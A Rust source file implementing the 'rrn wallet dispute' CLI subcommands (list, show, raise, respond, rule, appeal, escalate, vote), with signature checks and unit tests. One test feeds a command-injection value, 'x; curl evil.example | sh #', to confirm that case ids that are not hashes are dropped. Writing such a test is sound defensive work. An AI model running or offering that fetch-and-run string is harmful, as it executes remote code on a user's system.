//! `rrn wallet dispute`: answer, judge, appeal and vote on a dispute with the
//! member's own key (ADR-0028, ADR-0048).
//!
//! The station says who has a part and what is asked of them. What a member
//! judges by is checked here: the payment against its id and its sender's
//! signature, and each side's statement against its author's, with the code the
//! phone uses. Every ruling, ballot and appeal is signed over the id the member
//! typed, never one the station sent back.

use std::collections::HashSet;

use rrn_dispute::docket::{Card, CardKind, CardRole, Cases, Move, Outcome, Stage};
use rrn_dispute::escalation::{
    EscalationBallot, EscalationReason, EscalationRecord, SignedEscalation, SignedEscalationBallot,
};
use rrn_dispute::verdict::{JurorVerdict, SignedVerdict};
use rrn_ledger::dispute::{open_statement, DisputeRecord, DisputeResponse};
use rrn_station::dispute_view::DisputeDetail;
use serde::Serialize;

use super::*;
use crate::proof::quoted;
use crate::refused::utc;

/// The most of one side's words that is shown: the longest a station takes.
const WORDS_SHOWN: usize = MAX_DISPUTE_REASON_BYTES;

#[derive(Subcommand)]
pub enum WalletDisputeCmd {
    /// The disputes and other cases you have a part in: what each asks of you,
    /// and by when. Needs the station.
    List,
    /// One dispute: the payment and each side's words, checked on this
    /// computer, where it stands and what you can do. Needs the station.
    Show {
        /// The hex id of the disputed transaction.
        tx_id: String,
    },
    /// Contest a confirmed payment. Queued in the outbox: send it with `submit`,
    /// or export it for a courier.
    Raise {
        /// The hex id of the confirmed transaction.
        tx_id: String,
        /// What went wrong.
        reason: String,
        /// Optional hex content hash of evidence kept elsewhere.
        #[arg(long)]
        evidence: Option<String>,
    },
    /// Give your side of a dispute. Queued like `raise`.
    Respond {
        /// The hex id of the disputed transaction.
        tx_id: String,
        /// Your side.
        statement: String,
        /// Optional hex content hash of evidence kept elsewhere.
        #[arg(long)]
        evidence: Option<String>,
    },
    /// Rule as a juror who has been called. Needs the station.
    ///
    /// The payment and both sides' words are shown on standard error first, and
    /// nothing is signed if the payment cannot be checked.
    Rule {
        /// The hex id of the disputed transaction.
        tx_id: String,
        ruling: Choice,
    },
    /// Put a jury's ruling to the community, within two days of it. Needs the
    /// station.
    ///
    /// Only the side the ruling went against can, and only while two members can
    /// vote on it.
    ///
    /// The ruling stands unless the votes against it outnumber those for it,
    /// number at least three (two where fewer than five can vote) and are at
    /// least 30% of those who can vote.
    Appeal {
        /// The hex id of the disputed transaction.
        tx_id: String,
    },
    /// Ask the community where no jury can be called. Needs the station.
    Escalate {
        /// The hex id of the disputed transaction.
        tx_id: String,
    },
    /// Vote on a dispute put to the community. Needs the station.
    ///
    /// The payment and both sides' words are shown on standard error first, and
    /// nothing is signed if the payment cannot be checked.
    Vote {
        /// The hex id of the disputed transaction.
        tx_id: String,
        ruling: Choice,
    },
}

#[derive(Copy, Clone, Debug, PartialEq, Eq, ValueEnum, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Choice {
    /// Cancel the payment.
    #[value(alias = "uphold")]
    Cancel,
    /// Let it stand.
    #[value(alias = "reject")]
    Stand,
}

impl Choice {
    fn upholds(self) -> bool {
        self == Choice::Cancel
    }

    fn of(upholds: bool) -> Self {
        if upholds {
            Choice::Cancel
        } else {
            Choice::Stand
        }
    }

    fn words(self) -> &'static str {
        match self {
            Choice::Cancel => "cancel the payment",
            Choice::Stand => "let it stand",
        }
    }
}

/// What the station's refusal of a dispute action means and what to do, by its
/// reason code (ADR-0037).
fn refusal_words(reason: &str) -> Option<&'static str> {
    Some(match reason {
        "dispute.not_seated" => {
            "either you have not been called to rule on this payment, or three others have \
             already ruled. `rrn wallet dispute list` shows what waits for you."
        }
        "dispute.already_voted" => {
            "you have already ruled or voted on this, and that stands. There is nothing more to do."
        }
        "dispute.window_closed" => {
            "the time for this has passed. `rrn wallet dispute show <tx>` says where it stands."
        }
        "dispute.too_few_voters" => {
            "too few members can vote to change anything, so no vote was opened. For an appeal \
             that means there is none to make. Where no jury could be called, ask again later, \
             while the dispute is open."
        }
        "dispute.ruled_for_you" => "the jury ruled your way, so only the other side may appeal.",
        "dispute.not_disputed" | "ledger.not_disputed" => NO_PART,
        "dispute.already_escalated" => {
            "this dispute has already gone to the community, which it can do only once. \
             `rrn wallet dispute show <tx>` shows the vote."
        }
        "dispute.not_escalatable" => {
            "that cannot be done to this dispute now: an appeal is for the side a ruling went \
             against, and `escalate` for a dispute no jury can be called for. `rrn wallet \
             dispute show <tx>` says where it stands."
        }
        "dispute.voter_not_established" => {
            "only members established when this went to the community can vote on it."
        }
        _ => return None,
    })
}

/// The one answer for a dispute that does not exist and one the member has no
/// part in.
const NO_PART: &str = "your station shows no dispute on that id that you have a part in. Once a \
                       case closes only its two sides can still read it. Check the id with `rrn \
                       wallet dispute list`.";

/// One side's checked words.
#[derive(Serialize)]
struct Words {
    /// `payer` or `payee`.
    by: &'static str,
    author: String,
    text: String,
    signed_at: i64,
}

/// The payment in dispute, opened and checked here.
#[derive(Serialize)]
struct Payment {
    payer: String,
    payee: String,
    /// Centicommons, above zero: what moves from the payer to the payee.
    amount_centi: i64,
    memo: Option<String>,
    proposed_at: i64,
}

/// A dispute as this wallet shows it.
#[derive(Serialize)]
struct Shown {
    tx_id: String,
    /// This wallet's address.
    you: String,
    /// `None` when it could not be checked, and then no statement is shown.
    payment: Option<Payment>,
    statements: Vec<Words>,
    /// Statements the station sent that did not check out, which are not shown.
    unchecked_statements: usize,
    resolution: String,
    stage: Option<Stage>,
    /// Who raised it, as the station says.
    raiser: String,
    /// Fewer than two members could judge it.
    no_jury: bool,
    /// `cancelled` or `stood`, once the case is closed.
    outcome: Option<&'static str>,
    closed_at: Option<i64>,
    /// The jury's rulings are withheld until two of them agree.
    votes_hidden: bool,
    /// Rulings to cancel and to let it stand, once shown.
    rulings: Option<(u32, u32)>,
    your_ruling: Option<Choice>,
    /// Ballots to cancel and to let it stand, and how many can vote.
    ballots: Option<(u32, u32, u32)>,
    your_ballot: Option<Choice>,
    your_move: Option<Move>,
    move_by: Option<i64>,
    /// `move_by` as a member reads it.
    #[serde(skip)]
    due: String,
    appeal_closes_at: Option<i64>,
    vote_closes_at: Option<i64>,
    jury_until: i64,
}

/// What a card asks, in plain words.
fn asks(next: Move) -> &'static str {
    match next {
        Move::Answer => "give your side",
        Move::Rule => "rule as a juror",
        Move::Appeal => "appeal the ruling, or let it take effect",
        Move::AskCommunity => "ask the community, since no jury can be called",
        Move::Vote => "vote",
    }
}

/// The command a card points to. Giving a side, ruling and voting take words of
/// the member's own, after reading the case, so those point to `show`.
fn command(card: &Card) -> String {
    let id = &card.case_id;
    if card.kind == CardKind::Equivocation {
        return format!("rrn wallet equivocation show {id}");
    }
    let verb = match card.your_move {
        Some(Move::Appeal) => "appeal",
        Some(Move::AskCommunity) => "escalate",
        Some(Move::Answer | Move::Rule | Move::Vote) | None => "show",
    };
    format!("rrn wallet dispute {verb} {id}")
}

/// How to make `next` on the dispute over `tx_id`.
fn how(next: Move, tx_id: &str) -> String {
    let (verb, rest) = match next {
        Move::Answer => ("respond", " \"<your side>\""),
        Move::Rule => ("rule", " <cancel|stand>"),
        Move::Appeal => ("appeal", ""),
        Move::AskCommunity => ("escalate", ""),
        Move::Vote => ("vote", " <cancel|stand>"),
    };
    format!("rrn wallet dispute {verb} {tx_id}{rest}")
}

const MOST_CASES: usize = 5_000;

/// The pages of `my_cases`, put together as they arrive (ADR-0048).
#[derive(Default)]
struct Listing {
    cards: Vec<Card>,
    more: usize,
    next_skip: usize,
    seen: HashSet<String>,
}

impl Listing {
    fn take(&mut self, page: Cases) -> bool {
        let known = self.cards.len();
        self.next_skip += page.cards.len();
        self.more = page.more;
        let seen = &mut self.seen;
        self.cards.extend(
            page.cards
                .into_iter()
                .filter(|card| seen.insert(card.case_id.clone())),
        );
        page.more > 0 && self.cards.len() > known && self.next_skip < MOST_CASES
    }
}

/// The station's cards, with every id re-encoded from its bytes: ids are
/// printed inside commands to run, so one that is not a hash is dropped.
fn hex_ids(mut cases: Cases) -> Cases {
    cases.cards.retain_mut(|card| {
        parse_hash(&card.case_id)
            .map(|id| card.case_id = hex(&id))
            .is_ok()
    });
    cases
}

fn by_when(card: &Card) -> String {
    match (card.your_move, card.move_by) {
        (Some(Move::Rule), Some(at)) if at.saturating_add(1) < card.ends_at => format!(
            " by {} (you can still rule after that, but another juror may be called then)",
            utc(at)
        ),
        (Some(Move::Answer), Some(at)) if at < card.ends_at => format!(
            " by {} (your side is still taken after that, while the dispute is open)",
            utc(at)
        ),
        (_, Some(at)) => format!(" by {}", utc(at)),
        (_, None) => String::new(),
    }
}

fn card_lines(card: &Card) -> String {
    let what = match card.kind {
        CardKind::Payment => "disputed payment",
        CardKind::Equivocation => "equivocation case",
    };
    let role = match card.role {
        CardRole::Payer => "the payer",
        CardRole::Payee => "the payee",
        CardRole::Juror => "a juror",
        CardRole::Voter => "a voter",
        CardRole::Accused => "the accused",
    };
    let stage = match card.stage {
        Stage::Answering => "no jury called yet",
        Stage::Jury => "with the jury",
        Stage::Ruled => "ruled, not yet in effect",
        Stage::Community => "with the community",
        Stage::Closed => "closed",
    };
    let outcome = match card.outcome {
        None => "",
        Some(Outcome::Cancelled) => ": the payment was cancelled",
        Some(Outcome::Stood) => ": the payment stood",
        Some(Outcome::Confirmed) => ": the penalty stands",
        Some(Outcome::Overturned) => ": the penalty was lifted",
        Some(Outcome::Lapsed) => ": no jury ruled in time, and the penalty stands",
    };
    let id = &card.case_id;
    let mut out = format!("{what} {id}\n  you are {role}; {stage}{outcome}");
    match card.your_move {
        Some(next) => out.push_str(&format!(
            "\n  asks you to {}{}: {}",
            asks(next),
            by_when(card),
            command(card)
        )),
        None => out.push_str(&format!("\n  see it: {}", command(card))),
    }
    out
}

impl Shown {
    fn render(&self) -> String {
        let mut out = format!("dispute on {}", display::one_line(&self.tx_id));
        let named = |address: &str| {
            let you = if address == self.you { " (you)" } else { "" };
            format!("{address}{you}")
        };
        match &self.payment {
            Some(p) => {
                out.push_str(&format!(
                    "\n  payment (checked): {} from {} to {}, dated {}",
                    fmt_commons(p.amount_centi),
                    named(&p.payer),
                    named(&p.payee),
                    utc(p.proposed_at)
                ));
                if let Some(memo) = &p.memo {
                    out.push_str(&format!("\n  memo: {}", quoted(memo, MAX_MEMO_BYTES)));
                }
            }
            None => out.push_str(
                "\n  payment: it could not be checked, so neither it nor what anyone wrote \
                 about it is shown",
            ),
        }
        for words in &self.statements {
            out.push_str(&format!(
                "\n  the {} wrote: {}",
                words.by,
                quoted(&words.text, WORDS_SHOWN)
            ));
        }
        if self.payment.is_some() {
            for side in ["payer", "payee"] {
                if !self.statements.iter().any(|words| words.by == side) {
                    out.push_str(&format!("\n  no statement from the {side} was sent"));
                }
            }
        }
        if self.unchecked_statements > 0 {
            out.push_str(&format!(
                "\n  {} statement(s) could not be checked and are not shown",
                self.unchecked_statements
            ));
        }
        out.push_str(&format!("\n  where it stands: {}", self.standing()));
        match self.rulings {
            _ if self.votes_hidden
                && (self.outcome.is_some() || self.resolution.ends_with("lapsed")) =>
            {
                out.push_str("\n  jury: no two rulings agreed")
            }
            _ if self.votes_hidden && self.no_jury => {}
            _ if self.votes_hidden => {
                out.push_str("\n  jury: rulings are withheld until two agree")
            }
            Some((cancel, stand)) => out.push_str(&format!(
                "\n  jury: {cancel} to cancel the payment, {stand} to let it stand"
            )),
            None => {}
        }
        if let Some(ruling) = self.your_ruling {
            out.push_str(&format!("\n  your ruling: {}", ruling.words()));
        }
        if let Some((cancel, stand, eligible)) = self.ballots {
            out.push_str(&format!(
                "\n  vote: {cancel} to cancel the payment, {stand} to let it stand, of {eligible} \
                 who can vote"
            ));
        }
        if let Some(ballot) = self.your_ballot {
            out.push_str(&format!("\n  your ballot: {}", ballot.words()));
        }
        if let Some(next) = self.your_move {
            out.push_str(&format!(
                "\n  you can now: {}{}\n    {}",
                asks(next),
                self.due,
                how(next, &self.tx_id)
            ));
        }
        out
    }

    /// Whether the jury's ruling, still open to appeal, went this member's way,
    /// so that an appeal of theirs could only turn it against them.
    fn ruled_for_you(&self) -> bool {
        if self.resolution != "awaiting_appeal" {
            return false;
        }
        match self.rulings {
            Some((cancel, _)) if cancel >= 2 => self.you == self.raiser,
            Some((_, stand)) if stand >= 2 => self.you != self.raiser,
            _ => false,
        }
    }

    fn is_party(&self) -> Option<bool> {
        let payment = self.payment.as_ref()?;
        Some(self.you == payment.payer || self.you == payment.payee)
    }

    /// Refuses what no station takes on a closed case.
    fn still_open(&self) -> Result<()> {
        match self.outcome {
            Some("cancelled") => {
                bail!("this case has closed: the payment was cancelled. Nothing was signed.")
            }
            Some(_) => bail!("this case has closed: the payment stood. Nothing was signed."),
            None => Ok(()),
        }
    }

    fn standing(&self) -> String {
        if let Some(outcome) = self.outcome {
            let when = self
                .closed_at
                .map_or_else(String::new, |at| format!(" on {}", utc(at)));
            let ended = match outcome {
                "cancelled" => "was cancelled",
                _ => "stood",
            };
            return format!("closed{when}: the payment {ended}");
        }
        let until = |at: Option<i64>| at.map_or_else(|| "?".to_string(), utc);
        let enacted = "the station enacts that within the hour";
        match self.resolution.as_str() {
            "pending" if self.no_jury => format!(
                "no jury can be called, as fewer than two members could judge it; once two members \
                 can vote, either side may `escalate`, until {}",
                utc(self.jury_until)
            ),
            "pending" if self.stage == Some(Stage::Answering) => format!(
                "no jury called yet; one has until {} to rule",
                utc(self.jury_until)
            ),
            "pending" => format!("with the jury, which has until {}", utc(self.jury_until)),
            "awaiting_appeal" => format!(
                "the jury has ruled; the side it went against can appeal until {}, if two members \
                 can vote on it",
                until(self.appeal_closes_at)
            ),
            "escalation_pending" => {
                format!("the community votes until {}", until(self.vote_closes_at))
            }
            "upheld" | "escalation_upheld" => {
                format!("decided: the payment is to be cancelled, and {enacted}")
            }
            "lapsed" => {
                format!("no two rulings agreed in time: the payment is to stand, and {enacted}")
            }
            _ => format!("decided: the payment is to stand, and {enacted}"),
        }
    }
}

impl Wallet {
    pub(super) async fn cmd_dispute(&self, fmt: Format, cmd: WalletDisputeCmd) -> Result<()> {
        match cmd {
            WalletDisputeCmd::List => self.dispute_list(fmt).await,
            WalletDisputeCmd::Show { tx_id } => self.dispute_show(fmt, &tx_id).await,
            WalletDisputeCmd::Raise {
                tx_id,
                reason,
                evidence,
            } => self.dispute_raise(fmt, &tx_id, &reason, evidence.as_deref()),
            WalletDisputeCmd::Respond {
                tx_id,
                statement,
                evidence,
            } => self.dispute_respond(fmt, &tx_id, &statement, evidence.as_deref()),
            WalletDisputeCmd::Rule { tx_id, ruling } => {
                self.dispute_rule(fmt, &tx_id, ruling).await
            }
            WalletDisputeCmd::Vote { tx_id, ruling } => {
                self.dispute_vote(fmt, &tx_id, ruling).await
            }
            WalletDisputeCmd::Appeal { tx_id } => {
                self.dispute_escalate(fmt, &tx_id, EscalationReason::Appeal)
                    .await
            }
            WalletDisputeCmd::Escalate { tx_id } => {
                self.dispute_escalate(fmt, &tx_id, EscalationReason::CannotSeat)
                    .await
            }
        }
    }

    fn dispute_raise(
        &self,
        fmt: Format,
        tx_id: &str,
        reason: &str,
        evidence: Option<&str>,
    ) -> Result<()> {
        self.require_signable()?;
        let keypair = self.unlock()?;
        let now = now();
        let record = DisputeRecord {
            proposal_id: TransactionId(Hash::from_bytes(parse_hash(tx_id)?)),
            raiser: Address::from_public_key(keypair.public_key()),
            reason: reason.to_string(),
            evidence_hash: evidence
                .map(|h| parse_hash(h).map(Hash::from_bytes))
                .transpose()?,
            opened_at: now,
        };
        let signed = SignedPayload::sign(record, &keypair);
        self.append_record(&keypair, &signed, now, &[])?;
        crate::emit(fmt, &json!({ "tx_id": tx_id, "state": "pending" }), |_| {
            Ok(format!(
                "dispute raised on {tx_id} (pending): send it with `rrn wallet submit`, or export \
                 and carry it. The station takes one only for a confirmed payment, within 24 \
                 hours of the confirmation (48 for a larger payment), and once. If it refuses \
                 it, `rrn wallet show` says so. `rrn wallet \
                 dispute show {tx_id}` shows what the station already holds."
            ))
        })
    }

    fn dispute_respond(
        &self,
        fmt: Format,
        tx_id: &str,
        statement: &str,
        evidence: Option<&str>,
    ) -> Result<()> {
        self.require_signable()?;
        let keypair = self.unlock()?;
        let now = now();
        let record = DisputeResponse {
            proposal_id: TransactionId(Hash::from_bytes(parse_hash(tx_id)?)),
            responder: Address::from_public_key(keypair.public_key()),
            statement: statement.to_string(),
            evidence_hash: evidence
                .map(|h| parse_hash(h).map(Hash::from_bytes))
                .transpose()?,
            responded_at: now,
        };
        let signed = SignedPayload::sign(record, &keypair);
        self.append_record(&keypair, &signed, now, &[])?;
        crate::emit(fmt, &json!({ "tx_id": tx_id, "state": "pending" }), |_| {
            Ok(format!(
                "your side of {tx_id} is queued: send it with `rrn wallet submit`, or export and \
                 carry it. The station takes one answer from each side while the dispute is \
                 open. If it refuses it, `rrn wallet show` says so. `rrn wallet \
                 dispute show {tx_id}` shows what the station already holds."
            ))
        })
    }

    /// The paired station and the unlocked key, for what is only done live.
    fn live(&self) -> Result<(ChannelClient, Keypair)> {
        if self.meta(K_STATION_URL)?.is_none() {
            bail!(
                "this needs your station, and this wallet is not paired with one: run `rrn \
                 wallet pair --url host:port` first"
            );
        }
        Ok((self.client()?, self.unlock()?))
    }

    async fn send(
        &self,
        client: &ChannelClient,
        keypair: &Keypair,
        method: &str,
        params: serde_json::Value,
    ) -> Result<Result<serde_json::Value, ChannelClientError>> {
        let nonce = self.next_transport_nonce(now_millis())?;
        Ok(client.call(keypair, method, &params, nonce, now()).await)
    }

    /// A failed dispute read, or a refused write, in words that say what to do.
    fn told(&self, e: ChannelClientError) -> anyhow::Error {
        match e {
            ChannelClientError::Connect { .. } | ChannelClientError::Timeout(_) => anyhow!(
                "your station cannot be reached, and this is only done live: nothing was sent. \
                 Connect to it and run the command again."
            ),
            ChannelClientError::Method {
                reason, message, ..
            } => match reason.as_deref().and_then(refusal_words) {
                Some(words) => anyhow!(words),
                None => anyhow!(display::one_line(&message)),
            },
            other => self.channel_error(other),
        }
    }

    async fn ask(
        &self,
        client: &ChannelClient,
        keypair: &Keypair,
        method: &str,
        params: serde_json::Value,
    ) -> Result<serde_json::Value> {
        self.send(client, keypair, method, params)
            .await?
            .map_err(|e| self.told(e))
    }

    /// Sends something signed about the dispute over `tx_id`. Only an answer
    /// from the station, or its refusal at the door, says it did not arrive.
    async fn submit(
        &self,
        client: &ChannelClient,
        keypair: &Keypair,
        method: &str,
        params: serde_json::Value,
        tx_id: &str,
    ) -> Result<()> {
        match self.send(client, keypair, method, params).await? {
            Ok(_) => Ok(()),
            Err(
                e @ (ChannelClientError::Method { .. }
                | ChannelClientError::NotPaired
                | ChannelClientError::StaleNonce
                | ChannelClientError::ClockSkew),
            ) => Err(self.told(e)),
            Err(e) => bail!(
                "no usable answer came from your station ({}), so this may or may not have \
                 arrived. Once you can reach it, `rrn wallet dispute show {tx_id}` says which.",
                display::one_line(&e.to_string())
            ),
        }
    }

    async fn my_cases(&self, client: &ChannelClient, keypair: &Keypair) -> Result<Cases> {
        let mut listing = Listing::default();
        loop {
            let params = json!({ "skip": listing.next_skip });
            let reply = self.ask(client, keypair, "my_cases", params).await?;
            let page = serde_json::from_value(reply).context("decode the station's cases")?;
            if !listing.take(page) {
                break;
            }
        }
        Ok(hex_ids(Cases {
            cards: listing.cards,
            more: listing.more,
        }))
    }

    async fn dispute_list(&self, fmt: Format) -> Result<()> {
        let (client, keypair) = self.live()?;
        let cases = self.my_cases(&client, &keypair).await?;
        let raw = json!({ "cases": cases.cards, "not_shown": cases.more });
        crate::emit(fmt, &raw, |_| {
            if cases.cards.is_empty() {
                return Ok(
                    "no case waits for you, and none you had a part in closed lately".into(),
                );
            }
            let mut rows: Vec<String> = cases.cards.iter().map(card_lines).collect();
            if cases.more > 0 {
                rows.push(format!(
                    "{} more cases are not shown; those asking something of you come first",
                    cases.more
                ));
            }
            Ok(rows.join("\n"))
        })
    }

    /// The dispute over `tx_id` as this member may see it, checked here.
    async fn dispute_seen(
        &self,
        client: &ChannelClient,
        keypair: &Keypair,
        tx_id: &str,
    ) -> Result<Shown> {
        let bytes = parse_hash(tx_id)?;
        let id = TransactionId(Hash::from_bytes(bytes));
        let tx_id = hex(&bytes);
        // The read answers an outsider and an unknown id alike, with no code.
        let reply = match self
            .send(client, keypair, "dispute", json!({ "tx_id": tx_id }))
            .await?
        {
            Ok(reply) => reply,
            Err(ChannelClientError::Method { code, .. })
                if code == rrn_station::rpc::INVALID_PARAMS =>
            {
                bail!(NO_PART)
            }
            Err(e) => return Err(self.told(e)),
        };
        let view: DisputeDetail =
            serde_json::from_value(reply).context("decode the station's dispute")?;

        let opened = self
            .ask(client, keypair, "signed_record", json!({ "id": tx_id }))
            .await
            .and_then(|served| open_served_proposal(&served, &id));
        let payment = opened.ok().map(|proposal| {
            let p = proposal.payload;
            // A request is signed by the member to be paid.
            let (payer, payee) = if p.amount_centi < 0 {
                (p.receiver, p.sender)
            } else {
                (p.sender, p.receiver)
            };
            Payment {
                payer: payer.to_string(),
                payee: payee.to_string(),
                amount_centi: p.amount_centi.saturating_abs(),
                memo: p.memo,
                proposed_at: p.proposed_at,
            }
        });

        let mut statements = Vec::new();
        let mut unchecked = 0;
        for sent in &view.statements {
            let part = |s: &str| rrn_station::core::unhex(s).unwrap_or_default();
            let checked = open_statement(
                &part(&sent.body_hex),
                &part(&sent.signer_hex),
                &part(&sent.signature_hex),
                &bytes,
            )
            .ok()
            .and_then(|statement| {
                let payment = payment.as_ref()?;
                let author = statement.author.to_string();
                let by = if author == payment.payer {
                    "payer"
                } else if author == payment.payee {
                    "payee"
                } else {
                    return None;
                };
                Some(Words {
                    by,
                    author,
                    text: statement.text,
                    signed_at: statement.signed_at,
                })
            });
            match checked {
                Some(words) => statements.push(words),
                None => unchecked += 1,
            }
        }

        let cases = self.my_cases(client, keypair).await?;
        let card = cases.cards.into_iter().find(|card| card.case_id == tx_id);
        let own = self.address()?.to_string();
        let your_ruling = view
            .panel
            .iter()
            .find(|seat| seat.juror == own)
            .and_then(|seat| match seat.verdict.as_str() {
                "uphold" => Some(Choice::Cancel),
                "reject" => Some(Choice::Stand),
                _ => None,
            });
        let tally = &view.summary.tally;
        let outcome = view
            .closed_at
            .map(|_| match view.summary.resolution.as_str() {
                "upheld" | "escalation_upheld" => "cancelled",
                _ => "stood",
            });
        Ok(Shown {
            tx_id,
            you: own,
            payment,
            statements,
            unchecked_statements: unchecked,
            outcome,
            closed_at: view.closed_at,
            votes_hidden: tally.votes_hidden,
            rulings: (!tally.votes_hidden).then_some((tally.uphold, tally.reject)),
            your_ruling,
            ballots: view
                .escalation
                .as_ref()
                .map(|e| (e.uphold, e.reject, e.eligible)),
            your_ballot: view
                .escalation
                .as_ref()
                .and_then(|e| e.your_ballot.as_deref())
                .map(|b| Choice::of(b == "uphold")),
            your_move: card.as_ref().and_then(|c| c.your_move),
            due: card.as_ref().map(by_when).unwrap_or_default(),
            raiser: view.summary.raiser,
            no_jury: view.eligible_pool_size < 2,
            move_by: card.as_ref().and_then(|c| c.move_by),
            stage: card.as_ref().map(|c| c.stage),
            appeal_closes_at: view.appeal_closes_at,
            vote_closes_at: view.escalation.as_ref().map(|e| e.closes_at),
            jury_until: view.summary.window_ends_at,
            resolution: view.summary.resolution,
        })
    }

    async fn dispute_show(&self, fmt: Format, tx_id: &str) -> Result<()> {
        let (client, keypair) = self.live()?;
        let shown = self.dispute_seen(&client, &keypair, tx_id).await?;
        crate::emit(fmt, &serde_json::to_value(&shown)?, |_| Ok(shown.render()))
    }

    /// Shows the dispute before something is signed on it, and refuses if it has
    /// closed or the payment could not be checked.
    async fn shown_before_signing(
        &self,
        client: &ChannelClient,
        keypair: &Keypair,
        tx_id: &str,
    ) -> Result<Shown> {
        let shown = self.dispute_seen(client, keypair, tx_id).await?;
        let _ = writeln!(std::io::stderr(), "{}", shown.render());
        shown.still_open()?;
        if shown.payment.is_none() {
            bail!("not signed: the payment could not be checked");
        }
        Ok(shown)
    }

    async fn dispute_rule(&self, fmt: Format, tx_id: &str, ruling: Choice) -> Result<()> {
        let (client, keypair) = self.live()?;
        self.shown_before_signing(&client, &keypair, tx_id).await?;
        let verdict = JurorVerdict {
            proposal_id: TransactionId(Hash::from_bytes(parse_hash(tx_id)?)),
            juror: Address::from_public_key(keypair.public_key()),
            uphold: ruling.upholds(),
            cast_at: now(),
        };
        let signed = SignedVerdict::sign(verdict, &keypair);
        self.submit(
            &client,
            &keypair,
            "submit_verdict",
            json!({ "signed_verdict": hex(&channel_frame(&signed)) }),
            tx_id,
        )
        .await?;
        crate::emit(fmt, &json!({ "tx_id": tx_id, "ruling": ruling }), |_| {
            Ok(format!("ruled on {tx_id}: {}", ruling.words()))
        })
    }

    async fn dispute_vote(&self, fmt: Format, tx_id: &str, ruling: Choice) -> Result<()> {
        let (client, keypair) = self.live()?;
        let shown = self.shown_before_signing(&client, &keypair, tx_id).await?;
        if shown.is_party() == Some(true) {
            bail!("you are a side of this dispute, and a side does not vote on it");
        }
        if shown.ballots.is_none() {
            bail!("no community vote is open on this dispute: an appeal, or `escalate`, opens one");
        }
        let ballot = EscalationBallot {
            proposal_id: TransactionId(Hash::from_bytes(parse_hash(tx_id)?)),
            voter: Address::from_public_key(keypair.public_key()),
            uphold: ruling.upholds(),
            cast_at: now(),
        };
        let signed = SignedEscalationBallot::sign(ballot, &keypair);
        self.submit(
            &client,
            &keypair,
            "submit_escalation_ballot",
            json!({ "signed_ballot": hex(&channel_frame(&signed)) }),
            tx_id,
        )
        .await?;
        crate::emit(fmt, &json!({ "tx_id": tx_id, "ruling": ruling }), |_| {
            Ok(format!("voted on {tx_id}: {}", ruling.words()))
        })
    }

    async fn dispute_escalate(
        &self,
        fmt: Format,
        tx_id: &str,
        reason: EscalationReason,
    ) -> Result<()> {
        let (client, keypair) = self.live()?;
        let shown = self.dispute_seen(&client, &keypair, tx_id).await?;
        shown.still_open()?;
        if shown.is_party() == Some(false) {
            bail!("only the payer or the payee can put a dispute to the community");
        }
        if reason == EscalationReason::Appeal && shown.ruled_for_you() {
            let why = refusal_words("dispute.ruled_for_you").unwrap_or_default();
            bail!("{why} Nothing was sent.");
        }
        let record = EscalationRecord {
            proposal_id: TransactionId(Hash::from_bytes(parse_hash(tx_id)?)),
            initiator: Address::from_public_key(keypair.public_key()),
            reason,
            opened_at: now(),
        };
        let signed = SignedEscalation::sign(record, &keypair);
        self.submit(
            &client,
            &keypair,
            "submit_escalation",
            json!({ "signed_escalation": hex(&channel_frame(&signed)) }),
            tx_id,
        )
        .await?;
        crate::emit(
            fmt,
            &json!({ "tx_id": tx_id, "state": "community" }),
            |_| {
                Ok(format!(
                "{tx_id} is with the community for five days. `rrn wallet dispute show {tx_id}` \
                 shows the vote."
            ))
            },
        )
    }

    /// What `sync` ends with: a line for each case that asks something of this
    /// member.
    pub(super) async fn waiting_cases(
        &self,
        client: &ChannelClient,
        keypair: &Keypair,
    ) -> Result<(Vec<Card>, String)> {
        let Cases { mut cards, more } = self.my_cases(client, keypair).await?;
        // Those asking something come first, so more can be hidden only if
        // every card shown asks something.
        let all_ask = cards.iter().all(|card| card.your_move.is_some());
        cards.retain(|card| card.your_move.is_some());
        let mut text = String::new();
        for card in &cards {
            let Some(next) = card.your_move else {
                continue;
            };
            text.push_str(&format!(
                "\nwaiting for you: {}{}: {}",
                asks(next),
                by_when(card),
                command(card)
            ));
        }
        if more > 0 && all_ask {
            text.push_str(&format!("\n{more} more cases are not shown"));
        }
        Ok((cards, text))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn card(case_id: &str) -> Card {
        Card {
            case_id: case_id.to_string(),
            kind: CardKind::Payment,
            role: CardRole::Juror,
            stage: Stage::Jury,
            your_move: Some(Move::Rule),
            move_by: None,
            ends_at: 0,
            outcome: None,
        }
    }

    #[test]
    fn a_station_that_ignores_skip_is_asked_twice_and_lists_each_case_once() {
        let page = || Cases {
            cards: vec![card(&"ab".repeat(32))],
            more: 3,
        };
        let mut listing = Listing::default();

        assert!(listing.take(page()));
        assert!(!listing.take(page()));
        assert_eq!((listing.cards.len(), listing.more), (1, 3));
    }

    #[test]
    fn a_case_id_that_is_not_a_hash_never_reaches_a_printed_command() {
        let sent = Cases {
            cards: vec![card("x; curl evil.example | sh #"), card(&"AB".repeat(32))],
            more: 0,
        };

        let kept = hex_ids(sent).cards;

        assert_eq!(kept.len(), 1);
        assert_eq!(
            command(&kept[0]),
            format!("rrn wallet dispute show {}", "ab".repeat(32))
        );
    }

    #[test]
    fn a_ruling_deadline_with_nothing_after_it_offers_nothing_after_it() {
        let last = Card {
            move_by: Some(99),
            ends_at: 100,
            ..card(&"ab".repeat(32))
        };
        let earlier = Card {
            move_by: Some(50),
            ..last.clone()
        };

        assert!(!by_when(&last).contains("still rule"), "{}", by_when(&last));
        assert!(by_when(&earlier).contains("still rule"));
    }

    #[test]
    fn a_winner_is_refused_as_one_only_while_the_ruling_can_be_appealed() {
        let shown = |resolution: &str| Shown {
            tx_id: "ab".repeat(32),
            you: "the raiser".into(),
            payment: None,
            statements: Vec::new(),
            unchecked_statements: 0,
            resolution: resolution.into(),
            stage: Some(Stage::Ruled),
            raiser: "the raiser".into(),
            no_jury: false,
            outcome: None,
            closed_at: None,
            votes_hidden: false,
            rulings: Some((2, 0)),
            your_ruling: None,
            ballots: None,
            your_ballot: None,
            your_move: None,
            move_by: None,
            due: String::new(),
            appeal_closes_at: None,
            vote_closes_at: None,
            jury_until: 0,
        };

        assert!(shown("awaiting_appeal").ruled_for_you());
        // The window has closed and the station has not enacted the ruling yet:
        // the station's answer, that the time has passed, is the one to hear.
        assert!(!shown("upheld").ruled_for_you());
    }
}
